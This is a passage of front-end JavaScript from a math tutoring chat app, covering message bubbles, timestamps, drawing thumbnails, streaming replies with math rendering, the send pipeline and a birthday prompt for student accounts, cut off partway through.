            playBtn.innerHTML = '<i class="fas fa-play"></i><i class="fas fa-wave-square"></i><i class="fas fa-spinner"></i>';
            playBtn.setAttribute("title", "Play audio");
            playBtn.setAttribute("aria-label", "Play audio");
            playBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                playBtn.disabled = true;
                playBtn.classList.add('is-loading');
                const tutor = window.TUTOR_CONFIG[currentUser.selectedTutorId] || window.TUTOR_CONFIG['default'];
                const speakableText = generateSpeakableText(text);
                playAudio(speakableText, tutor.cartesiaVoiceId, bubble.id);
            });
            messageActionsFor(bubble).appendChild(playBtn);

            // Add emoji reaction functionality
            const reactionContainer = document.createElement('div');
            reactionContainer.className = 'message-reaction-container';

            const reactionDisplay = document.createElement('div');
            reactionDisplay.className = 'reaction-display';
            reactionContainer.appendChild(reactionDisplay);

            const reactionBtn = document.createElement('button');
            reactionBtn.className = 'reaction-add-btn';
            reactionBtn.innerHTML = '<i class="far fa-smile"></i>';
            reactionBtn.setAttribute('title', 'Add reaction');
            reactionBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                showEmojiPicker(bubble, reactionDisplay);
            });
            reactionContainer.appendChild(reactionBtn);

            bubble.appendChild(reactionContainer);
        }

        // "Not what I meant" recovery button on AI messages
        if (sender === 'ai') {
            const recoveryBtn = document.createElement('button');
            recoveryBtn.className = 'recovery-btn';
            recoveryBtn.title = 'Not what I meant';
            recoveryBtn.setAttribute('aria-label', 'Tell the tutor this is not what you meant');
            recoveryBtn.innerHTML = '<i class="fas fa-undo-alt"></i>';
            recoveryBtn.addEventListener('click', function() {
                const input = document.getElementById('chat-input');
                if (input) {
                    input.value = "That's not what I meant. Can you re-read my message and try again?";
                    const form = input.closest('form');
                    if (form) form.dispatchEvent(new Event('submit', { cancelable: true }));
                }
                this.disabled = true;
                this.style.opacity = '0.3';
            });
            messageActionsFor(bubble).appendChild(recoveryBtn);
        }

        // "Keep this" chip — on both sides of the conversation: a student's own
        // worked-out reasoning is as worth keeping as the tutor's explanation.
        attachNotebookChip(bubble, text);

        // Add timestamp to message — WHEN IT WAS SENT, not when it was drawn.
        // History re-renders used to stamp every old message with the current
        // clock, so the same greeting read 10:18 → 10:19 → 10:20 across reloads
        // (QA handoff 2026-10-14 §3.3). A live message has no sentAt and is
        // "now"; a message from another day also shows its date.
        const timestamp = document.createElement('span');
        timestamp.className = 'message-timestamp';
        const parsed = sentAt ? new Date(sentAt) : null;
        const when = parsed && !isNaN(parsed.getTime()) ? parsed : new Date();
        const hours = when.getHours();
        const minutes = when.getMinutes().toString().padStart(2, '0');
        const ampm = hours >= 12 ? 'PM' : 'AM';
        const displayHours = hours % 12 || 12;
        const sameDay = when.toDateString() === new Date().toDateString();
        const datePart = sameDay ? '' : `${when.toLocaleDateString([], { month: 'short', day: 'numeric' })}, `;
        timestamp.textContent = `${datePart}${displayHours}:${minutes} ${ampm}`;
        timestamp.setAttribute('data-sent-at', when.toISOString());
        placeTimestamp(bubble, timestamp);

        // Append bubble to messageContainer
        messageContainer.appendChild(bubble);

        // Append messageContainer to chatBox
        chatBox.appendChild(messageContainer);

        // Trigger entrance animation
        setTimeout(() => {
            bubble.classList.remove('message-enter');
            bubble.classList.add('message-entered');
        }, 10);

        // AUTO-START GHOST TIMER when AI asks a question
        if (sender === 'ai' && typeof autoStartGhostTimer === 'function') {
            autoStartGhostTimer(text);
        }

        // A tutor reply just landed — that is the first moment the product has
        // proved anything, and the only moment the "add to home screen" banner
        // is an offer rather than an interruption. pwa-register.js keeps the
        // banner suppressed until this fires (or the student comes back for a
        // second session).
        if (sender === 'ai' && window.MathmatixPWA) {
            window.MathmatixPWA.markValueMoment();
        }

        // In voice mode the voice engine already speaks every reply (the WS
        // streams TTS; the legacy path plays its own audio). Skipping the
        // chat's hands-free autoplay here is essential — otherwise the reply
        // plays twice, overlapping itself in a "round". voice-controller.js
        // appends AI turns via appendMessage(), which is what reaches this.
        if (sender === 'ai' && currentUser?.preferences?.handsFreeModeEnabled
            && !document.body.classList.contains('cr-voice')) {
            if (currentUser.preferences.autoplayTtsHandsFree && window.TUTOR_CONFIG) {
                 const playButtonForAutoplay = bubble.querySelector('.play-audio-btn');
                 if (playButtonForAutoplay) {
                    playButtonForAutoplay.disabled = true;
                    playButtonForAutoplay.classList.add('is-loading');
                 }
                 const tutor = window.TUTOR_CONFIG[currentUser.selectedTutorId] || window.TUTOR_CONFIG['default'];
                 const speakableText = generateSpeakableText(text);
                 playAudio(speakableText, tutor.cartesiaVoiceId, bubble.id);
            }
        }

        // Update watermark visibility based on message count
        updateChatWatermark();

        chatBox.scrollTop = chatBox.scrollHeight;
    }

    // Expose appendMessage, renderMathInElement, and renderMarkdownMath globally
    window.appendMessage = appendMessage;
    window.renderMathInElement = renderMathInElement;
    window.renderMarkdownMath = renderMarkdownMath;

    /**
     * Create a collapsed thumbnail preview of a drawing sequence.
     * Renders a small canvas inline in the chat message.
     * Click opens the full whiteboard with the drawing.
     */
    function createDrawingThumbnail(drawingSequence) {
        const wrapper = document.createElement('div');
        wrapper.className = 'drawing-thumbnail-wrapper';
        wrapper.style.cssText = `
            margin-top: 10px;
            max-width: 220px;
            max-height: 160px;
            overflow: hidden;
            border-radius: 12px;
            cursor: pointer;
            position: relative;
            background: #fafafa;
            border: 1px solid rgba(0,0,0,0.06);
            box-shadow: 0 2px 12px rgba(0,0,0,0.08);
            transition: transform 0.2s ease, box-shadow 0.2s ease;
        `;

        // Create a small offscreen canvas to render the thumbnail
        const thumbCanvas = document.createElement('canvas');
        thumbCanvas.width = 320;
        thumbCanvas.height = 240;
        thumbCanvas.style.cssText = `
            width: 220px;
            height: 165px;
            display: block;
            border-radius: 12px;
        `;

        // Render a simplified preview of the drawing sequence on the thumbnail canvas
        const ctx = thumbCanvas.getContext('2d');
        ctx.fillStyle = '#ffffff';
        ctx.fillRect(0, 0, 320, 240);
        renderDrawingThumbnail(ctx, drawingSequence, 320, 240);

        wrapper.appendChild(thumbCanvas);

        // "Tap to enlarge" hint
        const hint = document.createElement('div');
        hint.style.cssText = `
            position: absolute;
            bottom: 6px;
            right: 6px;
            background: rgba(255,255,255,0.85);
            backdrop-filter: blur(8px);
            -webkit-backdrop-filter: blur(8px);
            border-radius: 8px;
            padding: 3px 8px;
            font-size: 11px;
            color: #666;
            pointer-events: none;
            display: flex;
            align-items: center;
            gap: 4px;
        `;
        hint.innerHTML = '<span style="font-size: 13px;">⤢</span><span>Tap to enlarge</span>';
        wrapper.appendChild(hint);

        // Hover effects
        wrapper.addEventListener('mouseenter', () => {
            wrapper.style.transform = 'scale(1.02)';
            wrapper.style.boxShadow = '0 4px 20px rgba(0,0,0,0.12)';
        });
        wrapper.addEventListener('mouseleave', () => {
            wrapper.style.transform = '';
            wrapper.style.boxShadow = '0 2px 12px rgba(0,0,0,0.08)';
        });

        // Click to open full whiteboard with the drawing
        wrapper.addEventListener('click', () => {
            if (typeof renderDrawing === 'function') {
                renderDrawing(drawingSequence);
            }
        });

        return wrapper;
    }

    /**
     * Render a simplified preview of a drawing sequence onto a 2D canvas context.
     * Drawing sequences use pixel coordinates (default canvas: 450x500).
     * This scales them down to fit the thumbnail dimensions.
     */
    function renderDrawingThumbnail(ctx, sequence, width, height) {
        if (!sequence || !Array.isArray(sequence)) return;

        // Source canvas dimensions (from aiDrawingTools.js defaults)
        const srcW = 450;
        const srcH = 500;
        const scaleX = width / srcW;
        const scaleY = height / srcH;
        const scale = Math.min(scaleX, scaleY);

        // Center the scaled drawing
        const offsetX = (width - srcW * scale) / 2;
        const offsetY = (height - srcH * scale) / 2;

        function sx(px) { return offsetX + px * scale; }
        function sy(py) { return offsetY + py * scale; }

        for (const item of sequence) {
            ctx.save();
            switch (item.type) {
                case 'grid': {
                    // Draw a light grid background
                    const gs = (item.gridSize || 30) * scale;
                    ctx.strokeStyle = '#e8e8e8';
                    ctx.lineWidth = 0.5;
                    const cX = sx(srcW / 2);
                    const cY = sy(srcH / 2);
                    for (let x = cX; x < width; x += gs) {
                        ctx.beginPath(); ctx.moveTo(x, 0); ctx.lineTo(x, height); ctx.stroke();
                    }
                    for (let x = cX - gs; x > 0; x -= gs) {
                        ctx.beginPath(); ctx.moveTo(x, 0); ctx.lineTo(x, height); ctx.stroke();
                    }
                    for (let y = cY; y < height; y += gs) {
                        ctx.beginPath(); ctx.moveTo(0, y); ctx.lineTo(width, y); ctx.stroke();
                    }
                    for (let y = cY - gs; y > 0; y -= gs) {
                        ctx.beginPath(); ctx.moveTo(0, y); ctx.lineTo(width, y); ctx.stroke();
                    }
                    // Axes
                    ctx.strokeStyle = '#ccc';
                    ctx.lineWidth = 1;
                    ctx.beginPath(); ctx.moveTo(0, cY); ctx.lineTo(width, cY); ctx.stroke();
                    ctx.beginPath(); ctx.moveTo(cX, 0); ctx.lineTo(cX, height); ctx.stroke();
                    break;
                }
                case 'line': {
                    ctx.strokeStyle = item.color || '#333';
                    ctx.lineWidth = Math.max(1, (item.width || 2) * scale);
                    ctx.beginPath();
                    if (item.points && item.points.length >= 4) {
                        ctx.moveTo(sx(item.points[0]), sy(item.points[1]));
                        ctx.lineTo(sx(item.points[2]), sy(item.points[3]));
                    }
                    ctx.stroke();
                    break;
                }
                case 'circle': {
                    const pos = item.position || [0, 0];
                    const r = (item.radius || 4) * scale;
                    ctx.beginPath();
                    ctx.arc(sx(pos[0]) + r, sy(pos[1]) + r, r, 0, Math.PI * 2);
                    if (item.fill && item.fill !== 'transparent') {
                        ctx.fillStyle = item.fill;
                        ctx.fill();
                    }
                    if (item.stroke) {
                        ctx.strokeStyle = item.stroke;
                        ctx.lineWidth = (item.strokeWidth || 1) * scale;
                        ctx.stroke();
                    }
                    break;
                }
                case 'rectangle': {
                    const pos = item.position || [item.x || 0, item.y || 0];
                    const rw = (item.width || 50) * scale;
                    const rh = (item.height || 50) * scale;
                    if (item.fill && item.fill !== 'transparent') {
                        ctx.fillStyle = item.fill;
                        ctx.globalAlpha = item.opacity || 0.3;
                        ctx.fillRect(sx(pos[0]), sy(pos[1]), rw, rh);
                        ctx.globalAlpha = 1;
                    }
                    ctx.strokeStyle = item.stroke || item.color || '#333';
                    ctx.lineWidth = (item.strokeWidth || 1) * scale;
                    ctx.strokeRect(sx(pos[0]), sy(pos[1]), rw, rh);
                    break;
                }
                case 'text': {
                    const pos = item.position || [0, 0];
                    ctx.fillStyle = item.color || '#333';
                    const fontSize = Math.max(8, (item.fontSize || 14) * scale);
                    ctx.font = `${fontSize}px system-ui, sans-serif`;
                    ctx.textAlign = 'left';
                    ctx.fillText(item.content || item.text || '', sx(pos[0]), sy(pos[1]) + fontSize);
                    break;
                }
                case 'function': {
                    ctx.strokeStyle = item.color || '#3b82f6';
                    ctx.lineWidth = 1.5;
                    ctx.beginPath();
                    let started = false;
                    const fn = item.function;
                    if (fn) {
                        const xMin = item.xMin || -10;
                        const xMax = item.xMax || 10;
                        const cX = srcW / 2;
                        const cY = srcH / 2;
                        const gs = 30; // grid size in pixels
                        for (let px = 0; px < srcW; px += 3) {
                            const mx = (px - cX) / gs;
                            if (mx < xMin || mx > xMax) continue;
                            try {
                                const my = Function('x', `return ${fn}`)(mx);
                                if (isFinite(my)) {
                                    const canvasY = cY - my * gs;
                                    if (!started) { ctx.moveTo(sx(px), sy(canvasY)); started = true; }
                                    else ctx.lineTo(sx(px), sy(canvasY));
                                } else { started = false; }
                            } catch { started = false; }
                        }
                    }
                    ctx.stroke();
                    break;
                }
            }
            ctx.restore();
        }
    }

    // Expose createDrawingThumbnail globally
    window.createDrawingThumbnail = createDrawingThumbnail;

    // Quick Reply Suggestion Chips (contextual help)
    const suggestionsContainer = document.getElementById('suggestion-chips-container');

    function showSuggestions(suggestions) {
        if (!suggestionsContainer || !suggestions || suggestions.length === 0) return;

        // Clear existing chips
        suggestionsContainer.innerHTML = '';

        // Create chip elements
        suggestions.forEach(suggestion => {
            const chip = document.createElement('button');
            chip.className = 'suggestion-chip';
            chip.textContent = suggestion.text;

            // Click handler - fills input but doesn't auto-send
            chip.addEventListener('click', () => {
                if (userInput) {
                    userInput.textContent = suggestion.message;
                    userInput.focus();
                    // Trigger resize if needed
                    if (userInput.dispatchEvent) {
                        userInput.dispatchEvent(new Event('input', { bubbles: true }));
                    }
                }
                // Hide suggestions after selection
                hideSuggestions();
            });

            suggestionsContainer.appendChild(chip);
        });

        // Show with animation
        suggestionsContainer.style.display = 'flex';
        setTimeout(() => {
            suggestionsContainer.style.opacity = '1';
            suggestionsContainer.style.maxHeight = '100px';
        }, 10);
    }

    function hideSuggestions() {
        if (!suggestionsContainer) return;

        suggestionsContainer.style.opacity = '0';
        suggestionsContainer.style.maxHeight = '0';
        setTimeout(() => {
            suggestionsContainer.style.display = 'none';
        }, 300);
    }

    // Show default suggestions on load (these will become contextual later)
    function showDefaultSuggestions() {
        const defaultSuggestions = [
            { text: "💡 Give me a hint", message: "Can you give me a hint?" },
            { text: "📝 Show me an example", message: "Can you show me an example problem?" },
            { text: "🔄 Explain differently", message: "Can you explain that a different way?" },
            { text: "🧒 Explain like I'm in 3rd grade", message: "Explain this like I'm in 3rd grade. Use simple words, fun examples, and make it really easy to understand." }
        ];
        showSuggestions(defaultSuggestions);
    }

    // Expose globally so we can call from other contexts
    window.showSuggestions = showSuggestions;
    window.hideSuggestions = hideSuggestions;

    // Helper function to start a streaming message (creates empty bubble with avatar)
    function startStreamingMessage() {
        if (!chatBox) return null;

        _streamRawText = ''; // Reset raw text accumulator

        // Create message container with avatar (same structure as appendMessage)
        const messageContainer = document.createElement("div");
        messageContainer.className = "message-container ai";

        // Add tutor avatar
        if (currentUser && currentUser.selectedTutorId && typeof TUTOR_CONFIG !== 'undefined') {
            const avatar = document.createElement("div");
            avatar.className = "message-avatar";
            const tutor = TUTOR_CONFIG[currentUser.selectedTutorId] || TUTOR_CONFIG.default;
            const portraitSrc = (window.getTutorPortraitSrc && window.getTutorPortraitSrc(currentUser.selectedTutorId))
                || (tutor && tutor.image ? `/images/tutor_avatars/${tutor.image}` : null);
            if (portraitSrc) {
                avatar.innerHTML = `<img src="${portraitSrc}" alt="${tutor.name || 'Tutor'}" />`;
            }
            messageContainer.appendChild(avatar);
        }

        const bubble = document.createElement("div");
        bubble.className = "message ai streaming";
        bubble.id = `message-${Date.now()}-${Math.random()}`;
        bubble.dataset.messageIndex = messageIndexCounter++;

        const textNode = document.createElement('span');
        textNode.className = 'message-text';
        textNode.textContent = ''; // Start empty
        bubble.appendChild(textNode);

        messageContainer.appendChild(bubble);
        chatBox.appendChild(messageContainer);
        chatBox.scrollTop = chatBox.scrollHeight;

        return { bubble, textNode, messageContainer };
    }

    // Accumulate raw text for streaming. The render is throttled to ~120ms
    // because KaTeX, while synchronous, re-parses the entire accumulated
    // string on every call — long responses with embedded math become
    // O(n²) main-thread work and freeze the page. Buffer chunks here; a
    // single timer flushes the latest text. finalizeStreamingMessage clears
    // the timer and does the authoritative final render.
    let _streamRawText = '';
    let _streamRenderTimer = null;
    let _streamRenderTarget = null;
    const STREAM_RENDER_INTERVAL_MS = 120;

    function _flushStreamRender() {
        _streamRenderTimer = null;
        const ref = _streamRenderTarget;
        if (!ref || !ref.textNode) return;
        if (ref.bubble.classList.contains('ai')) {
            ref.textNode.innerHTML = renderMarkdownMath(_streamRawText);
        } else {
            ref.textNode.textContent = _streamRawText;
        }
        if (chatBox) chatBox.scrollTop = chatBox.scrollHeight;
    }

    // Helper function to append a chunk to a streaming message
    function appendStreamingChunk(messageRef, chunk) {
        if (!messageRef || !messageRef.textNode) return;

        _streamRawText += chunk;
        _streamRenderTarget = messageRef;

        if (_streamRenderTimer == null) {
            _streamRenderTimer = setTimeout(_flushStreamRender, STREAM_RENDER_INTERVAL_MS);
        }
    }

    // Finalize streaming message (add audio, reactions, etc.)
    function finalizeStreamingMessage(messageRef, fullText) {
        if (!messageRef || !messageRef.bubble) return;

        // Cancel any pending throttled render so a stale flush can't paint
        // over the authoritative final render below (or, worse, write into
        // the next message's bubble if a new turn starts immediately).
        if (_streamRenderTimer != null) {
            clearTimeout(_streamRenderTimer);
            _streamRenderTimer = null;
        }
        _streamRenderTarget = null;

        messageRef.bubble.classList.remove('streaming');
        messageRef.bubble.dataset.rawText = fullText || ''; // Store raw text for TTS (avoids KaTeX DOM triple-read)

        // Final clean render with the complete text — KaTeX is synchronous,
        // so no debounce or async needed. This catches any LaTeX delimiters
        // that were split across chunks during streaming.
        if (messageRef.textNode) {
            messageRef.textNode.innerHTML = renderMarkdownMath(fullText);
        }

        // A worked derivation builds each line out of the one above it (math-morph.js).
        // Presentation only, best-effort: it reads the KaTeX just rendered and changes no content.
        try { if (window.MathMorph) window.MathMorph.play(messageRef.bubble); } catch { /* never block a reply on an animation */ }

        // Add audio playback button
        if (typeof playAudio === 'function') {
            const playBtn = document.createElement("button");
            playBtn.className = "play-audio-btn";
            playBtn.innerHTML = '<i class="fas fa-play"></i><i class="fas fa-wave-square"></i><i class="fas fa-spinner"></i>';
            playBtn.setAttribute("title", "Play audio");
            playBtn.setAttribute("aria-label", "Play audio");
            playBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                playBtn.disabled = true;
                playBtn.classList.add('is-loading');
                const tutor = window.TUTOR_CONFIG?.[currentUser?.selectedTutorId] || window.TUTOR_CONFIG?.['default'];
                const speakableText = generateSpeakableText(fullText);
                playAudio(speakableText, tutor?.cartesiaVoiceId, messageRef.bubble.id);
            });
            messageActionsFor(messageRef.bubble).appendChild(playBtn);
        }

        // Add emoji reaction container (if updateReaction function exists)
        if (typeof updateReaction === 'function') {
            const reactionContainer = document.createElement('div');
            reactionContainer.className = 'reaction-container';
            const reactions = ['😊', '🤔', '😕', '🎉'];
            reactions.forEach(emoji => {
                const reactionBtn = document.createElement('button');
                reactionBtn.className = 'reaction-btn';
                reactionBtn.textContent = emoji;
                reactionBtn.title = `React with ${emoji}`;
                reactionBtn.onclick = async () => {
                    await updateReaction(messageRef.bubble.dataset.messageIndex, emoji);
                };
                reactionContainer.appendChild(reactionBtn);
            });
            messageRef.bubble.appendChild(reactionContainer);
        }

        // Streamed replies never pass through appendMessage, so they need
        // their own chip — attached here, once the full text is known.
        attachNotebookChip(messageRef.bubble, fullText);

        // ...and their own timestamp. Reloaded history stamps every tutor
        // bubble (appendMessage), so a live reply without one read as a
        // different kind of message until the next refresh. Same format.
        if (!messageRef.bubble.querySelector('.message-timestamp')) {
            const timestamp = document.createElement('span');
            timestamp.className = 'message-timestamp';
            const when = new Date();
            const hours = when.getHours();
            const minutes = when.getMinutes().toString().padStart(2, '0');
            timestamp.textContent = `${hours % 12 || 12}:${minutes} ${hours >= 12 ? 'PM' : 'AM'}`;
            timestamp.setAttribute('data-sent-at', when.toISOString());
            placeTimestamp(messageRef.bubble, timestamp);
        }
    }

    // Helper function to extract text with LaTeX from contenteditable
    function extractMessageText(element) {
        let result = '';
        const walker = document.createTreeWalker(element, NodeFilter.SHOW_TEXT | NodeFilter.SHOW_ELEMENT, null, false);
        let node;

        while (node = walker.nextNode()) {
            if (node.nodeType === Node.TEXT_NODE) {
                // Skip text nodes inside math containers or inline equation boxes
                let parent = node.parentElement;
                let insideMathElement = false;
                while (parent && parent !== element) {
                    if (parent.classList && (
                        parent.classList.contains('math-container') ||
                        parent.classList.contains('math-block-container') ||
                        parent.classList.contains('inline-eq-box')
                    )) {
                        insideMathElement = true;
                        break;
                    }
                    parent = parent.parentElement;
                }

                if (!insideMathElement) {
                    // Clean up zero-width spaces left by equation box navigation
                    result += node.textContent.replace(/\u200B/g, '');
                }
            } else if (node.nodeType === Node.ELEMENT_NODE) {
                // Inline equation box: extract LaTeX from data-latex or live math-field
                if (node.classList.contains('inline-eq-box')) {
                    let latex = node.getAttribute('data-latex');
                    // If box is still active (not yet sealed), grab value from math-field
                    if (!latex) {
                        const mf = node.querySelector('math-field');
                        if (mf) latex = (mf.value || '').trim();
                    }
                    if (latex) {
                        result += `\\(${latex}\\)`;
                    }
                // Multi-line math block: each .math-block-line becomes its own line
                } else if (node.classList.contains('math-block-container')) {
                    const lines = node.querySelectorAll('.math-block-line');
                    lines.forEach((line, i) => {
                        const latex = line.getAttribute('data-latex');
                        if (latex) {
                            if (i > 0) result += '\n';
                            result += `\\(${latex}\\)`;
                        }
                    });
                } else if (node.classList.contains('math-container') && !node.classList.contains('math-block-line')) {
                    const latex = node.getAttribute('data-latex');
                    if (latex) {
                        result += `\\(${latex}\\)`;
                    }
                }
            }
        }

        return result;
    }

    /**
     * Send a message - uses the message queue to handle back-to-back messages gracefully
     */
    // Final-pass auto-math conversion that runs on send. Catches the
    // case where a student types "X^2" and hits Send without a trailing
    // separator — the live converter wouldn't have fired. Mirrors the
    // BARE_NAMES / BACKSLASH_NAMES + super/sub/fraction patterns used
    // in the live converter; only operates on text outside existing
    // \(...\) math blocks so we never double-wrap.
    function convertTrailingMathOnSend(s) {
        if (!s) return s;
        // Skip if already inside any LaTeX delimiters somewhere — be safe
        // and only process tokens at end of segments delimited by spaces
        // or punctuation.
        const BARE = { pi: '\\pi', infinity: '\\infty', inf: '\\infty' };
        const BS = {
            alpha: '\\alpha', beta: '\\beta', gamma: '\\gamma',
            delta: '\\delta', epsilon: '\\epsilon', zeta: '\\zeta',
            eta: '\\eta', theta: '\\theta', iota: '\\iota', kappa: '\\kappa',
            lambda: '\\lambda', mu: '\\mu', nu: '\\nu', xi: '\\xi',
            rho: '\\rho', sigma: '\\sigma', tau: '\\tau', upsilon: '\\upsilon',
            phi: '\\phi', chi: '\\chi', psi: '\\psi', omega: '\\omega',
            Gamma: '\\Gamma', Delta: '\\Delta', Theta: '\\Theta',
            Lambda: '\\Lambda', Xi: '\\Xi', Pi: '\\Pi', Sigma: '\\Sigma',
            Upsilon: '\\Upsilon', Phi: '\\Phi', Psi: '\\Psi', Omega: '\\Omega',
        };
        // Walk segments split by whitespace; convert each segment if it
        // matches a math pattern. Existing \(...\) blocks pass through
        // because they don't match the trailing patterns.
        return s.split(/(\s+)/).map(seg => {
            if (!seg.trim()) return seg;
            // Skip if this segment already contains LaTeX delimiters
            if (/\\\(|\\\)|\\\[|\\\]/.test(seg)) return seg;

            // Try patterns in order — match the WHOLE segment for safety
            let m;
            // Braced super/subscript: x^{abc}, x_{max}
            m = seg.match(/^([a-zA-Z]\w*)\^\{([^}]+)\}$/);
            if (m) return `\\(${m[1]}^{${m[2]}}\\)`;
            m = seg.match(/^([a-zA-Z]\w*)_\{([^}]+)\}$/);
            if (m) return `\\(${m[1]}_{${m[2]}}\\)`;
            // Simple super/subscript: x^2, x^n, a^-1, x_0, v_max
            m = seg.match(/^([a-zA-Z]\w?)\^(-?\w)$/);
            if (m) return `\\(${m[1]}^{${m[2]}}\\)`;
            m = seg.match(/^([a-zA-Z]\w?)_(\w+)$/);
            if (m) return `\\(${m[1]}_{${m[2]}}\\)`;
            // Fraction: 1/2, 12/34
            m = seg.match(/^(\d+)\/(\d+)$/);
            if (m) return `\\(\\frac{${m[1]}}{${m[2]}}\\)`;
            // Named symbols (bare or backslash form)
            m = seg.match(/^(\\?)([A-Za-z]+)$/);
            if (m) {
                const slash = m[1], word = m[2];
                if (slash === '\\') {
                    const tex = BARE[word] || BS[word];
                    if (tex) return `\\(${tex}\\)`;
                } else {
                    const tex = BARE[word];
                    if (tex) return `\\(${tex}\\)`;
                }
            }
            return seg;
        }).join('');
    }

    // Programmatic send for surfaces outside the composer — today, the math
    // workspace's fill-in-the-blank scaffolds. Routing through sendMessage()
    // rather than POSTing directly is deliberate: a blank answer then travels
    // the exact path a typed one does (usage gate, diagnose/verify, XP,
    // transcript), so there is no second grading path to keep honest.
    // Returns false when the send could not happen, which leaves the caller's
    // UI editable rather than falsely reporting success.
    window.mmSendChatMessage = function (text) {
        const t = String(text == null ? '' : text).trim();
        if (!t || !userInput) return false;
        try {
            userInput.textContent = t;
            sendMessage();
            return true;
        } catch (err) {
            console.error('[chat] programmatic send failed:', err);
            return false;
        }
    };

    // Ask the tutor about a problem the student selected off a docked source
    // (Living Workspace, spec §5.3). The crop rides the NORMAL chat path —
    // upload, OCR, diagnose, transcript — plus a sourceRef so the posed
    // problem links back to the worksheet region it came from.
    window.mmAskAboutRegion = function (file, text, sourceRef) {
        if (!file) return false;
        try {
            queueMessage(String(text || "Can we work on this problem from my worksheet?"), [file], null, { sourceRef: sourceRef || null });
            return true;
        } catch (err) {
            console.error('[chat] region ask failed:', err);
            return false;
        }
    };

    function sendMessage() {
        // Seal any active inline equation boxes so their data-latex is set
        if (window.InlineEquationBox) {
            window.InlineEquationBox.sealAll();
        }

        // If math keyboard is active, grab its content first
        const mkFieldEl = document.getElementById('math-keyboard-field');
        const mkWrapperEl = document.getElementById('math-input-wrapper');
        let mathLatex = '';
        if (mkFieldEl && mkWrapperEl && mkWrapperEl.style.display !== 'none') {
            mathLatex = (mkFieldEl.value || '').trim();
        }

        let messageText = extractMessageText(userInput).trim();
        // Final-pass auto-math conversion: catch trailing math patterns
        // that the student typed without a separator (e.g. "X^2" + Send).
        messageText = convertTrailingMathOnSend(messageText);

        // Append math-field LaTeX (wrapped for rendering)
        if (mathLatex) {
            messageText = messageText ? messageText + ' \\(' + mathLatex + '\\)' : '\\(' + mathLatex + '\\)';
            mkFieldEl.value = '';
        }

        if (!messageText && attachedFiles.length === 0) return;

        // If math mode is on, deactivate without re-inserting (we already captured the value)
        if (typeof mathModeOn !== 'undefined' && mathModeOn && mkFieldEl) {
            mkFieldEl.value = ''; // already captured
            const mkPanelEl = document.getElementById('math-keyboard-panel');
            const mkHelperEl = document.getElementById('mk-helper-text');
            if (mkPanelEl) mkPanelEl.style.display = 'none';
            if (mkWrapperEl) mkWrapperEl.style.display = 'none';
            if (mkHelperEl) mkHelperEl.style.display = 'none';
            userInput.style.display = '';
            if (openEquationBtn) openEquationBtn.classList.remove('mk-active');
            mathModeOn = false;
        }

        // Capture response time from ghost timer
        let responseTime = null;
        if (typeof getResponseTimeAndStop === 'function') {
            responseTime = getResponseTimeAndStop();
        }

        // Clear input immediately for responsive UX
        userInput.textContent = "";
        userInput.setAttribute('data-placeholder', "Ask a math question...");
        // Dismiss the soft keyboard on mobile so the conversation is visible.
        if (window.matchMedia && window.matchMedia('(max-width: 768px)').matches) {
            userInput.blur();
        }

        // Copy attached files and clear them from UI
        const filesToSend = attachedFiles.length > 0 ? [...attachedFiles] : [];
        if (filesToSend.length > 0) {
            console.log(`[Frontend] Queuing ${filesToSend.length} file(s)`);
            clearAllFiles();
        }

        // Hide the mobile math symbol strip if it was open
        const _strip = document.getElementById('mobile-math-strip');
        if (_strip && _strip.style.display !== 'none') {
            _strip.style.display = 'none';
            const _btn = document.getElementById('insert-equation-btn');
            if (_btn) _btn.classList.remove('mk-active');
        }

        // Queue the message for processing
        queueMessage(messageText, filesToSend, responseTime);
    }
    
    function showThinkingIndicator(show) {
        if (thinkingIndicator) thinkingIndicator.style.display = show ? "flex" : "none";
        // Every new wait starts from the generic label; stage statuses from
        // the pipeline (type:'status' SSE events) refine it as they arrive.
        if (show) setThinkingStatus(null);
    }

    // Honest pipeline-stage status under the thinking dots ("checking" fires
    // while the math verifier runs, "writing" as the reply starts to stream).
    // Persona-aware: uses the selected tutor's name when available.
    function setThinkingStatus(stage) {
        if (!thinkingIndicator) return;
        const textEl = thinkingIndicator.querySelector('.thinking-indicator-text');
        if (!textEl) return;
        const name = (window.TUTOR_CONFIG && currentUser?.selectedTutorId
            && window.TUTOR_CONFIG[currentUser.selectedTutorId]?.name) || 'Your tutor';
        const labels = {
            checking: `${name} is checking your work…`,
            writing: `${name} is writing back…`,
        };
        textEl.textContent = labels[stage] || `${name} is thinking...`;
    }

    /**
     * One-time date-of-birth prompt for students whose accounts predate the
     * fixed DOB writers. Non-blocking: "Later" snoozes it for this session,
     * and it disappears forever once a DOB is saved (write-once server-side).
     * If the saved DOB reveals an under-13 without parental consent, the card
     * routes to complete-profile.html, which shows the parent-link flow.
     */
    function maybeShowDobPrompt() {
        if (!currentUser || currentUser.role !== 'student') return;
        if (currentUser.dateOfBirth) return;
        try { if (sessionStorage.getItem('mmDobPromptLater')) return; } catch (_) {}
        if (!chatBox || chatBox.querySelector('.dob-prompt-card')) return;

        const card = document.createElement('div');
        card.className = 'message-container dob-prompt-card';
        const today = new Date().toISOString().slice(0, 10);
        card.innerHTML = `<div class="message" style="text-align:center; max-width:420px; margin:10px auto; padding:16px; border:1px solid var(--clr-border,#e2e8f0); border-radius:12px; background:var(--clr-bg-subtle,#f8fafb);">
            <div style="font-weight:600; margin-bottom:4px;">Quick one — when's your birthday? 🎂</div>
            <div style="font-size:.9rem; color:var(--clr-text-dim,#5b6876); margin-bottom:10px;">It helps us keep Mathmatix safe and age-appropriate. We never show it to anyone.</div>
            <input type="date" class="dob-prompt-input" aria-label="Your birthday" max="${today}" style="padding:8px 12px; font-size:1rem; border:1px solid var(--clr-border,#e2e8f0); border-radius:8px; margin-bottom:10px;">
            <div class="dob-prompt-status" style="font-size:.85rem; color:#dc3545; min-height:1em; margin-bottom:6px;"></div>
            <div style="display:flex; gap:8px; justify-content:center;">
                <button type="button" class="btn btn-primary dob-prompt-save">Save</button>
                <button type="button" class="btn btn-secondary dob-prompt-later">Later</button>
            </div>
        </div>`;
        chatBox.appendChild(card);

        const input = card.querySelector('.dob-prompt-input');
        const statusEl = card.querySelector('.dob-prompt-status');
        const saveBtn = card.querySelector('.dob-prompt-save');

        card.querySelector('.dob-prompt-later').addEventListener('click', () => {
            try { sessionStorage.setItem('mmDobPromptLater', '1'); } catch (_) {}
            card.remove();
        });

        saveBtn.addEventListener('click', async () => {
            const value = (input.value || '').trim();
            if (!value) { statusEl.textContent = 'Pick your birthday first.'; return; }
            saveBtn.disabled = true;
